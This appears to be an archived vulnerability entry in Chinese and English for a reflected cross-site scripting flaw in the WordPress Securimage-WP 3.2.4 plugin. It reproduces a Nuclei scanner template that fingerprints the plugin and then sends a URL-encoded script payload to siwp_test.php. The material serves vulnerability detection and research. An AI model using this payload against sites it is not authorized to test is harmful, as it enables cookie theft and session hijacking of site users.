---
title: 'wp-securimage-xss: WordPress Securimage-WP 3.2.4 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Securimage
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-securimage-xss.yaml
biupoc_url: https://poc.biu.life/ti/Aovwc85GjTafQeMlX5Kk0b8GwQZgea2AgKOqsGGeNcrFLvMTgYi9-RQlnFvyMFis4AbDIvKSs0F9FVezJ2QTRFo8_kH0Knusn5Qs9zaAMyWZiQK-LFgl
references:
- https://wpscan.com/vulnerability/cd33cfd0-0cf6-4706-a721-ea8b867177a5/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-securimage-wp-cross-site-scripting-3-2-4/
- https://www.zeroscience.mk/advisories/ZSL-2013-5140.html
- https://jetpack.com/features/security/library/securimage-wp-plugin/
---

# wp-securimage-xss: WordPress Securimage-WP 3.2.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Aovwc85GjTafQeMlX5Kk0b8GwQZgea2AgKOqsGGeNcrFLvMTgYi9-RQlnFvyMFis4AbDIvKSs0F9FVezJ2QTRFo8_kH0Knusn5Qs9zaAMyWZiQK-LFgl) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Securimage
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Securimage-WP 3.2.4 plugin contains a cross-site scripting vulnerability via siwp_test.php. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-securimage-xss

info:
  name: WordPress Securimage-WP 3.2.4 - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress Securimage-WP 3.2.4 plugin contains a cross-site scripting vulnerability via siwp_test.php. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/38510
    - http://web.archive.org/web/20210123054214/https://www.securityfocus.com/bid/59816/info
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: edb,wordpress,xss,wp-plugin,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/securimage-wp/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'Securimage-WP'
          - 'Tags:'
        condition: and

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/securimage-wp/siwp_test.php/%22/%3E%3Cscript%3Ealert(1);%3C/script%3E?tested=1'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<script>alert(1)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b19e65c5a18f73c3b2bf5b241ed59f461dcc4211b581b63db91027959c203ac6022100e6c6f7c5b739053bcdc9e1e390f4a5494e8afdc84c9f48c4e863f212610e6c5e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-securimage-xss-wordpress-securimage-wp-3-2-4-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-securimage-xss-wordpress-securimage-wp-3-2-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-securimage-xss.yaml
- https://wpscan.com/vulnerability/cd33cfd0-0cf6-4706-a721-ea8b867177a5/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-securimage-wp-cross-site-scripting-3-2-4/
- https://www.zeroscience.mk/advisories/ZSL-2013-5140.html
- https://jetpack.com/features/security/library/securimage-wp-plugin/
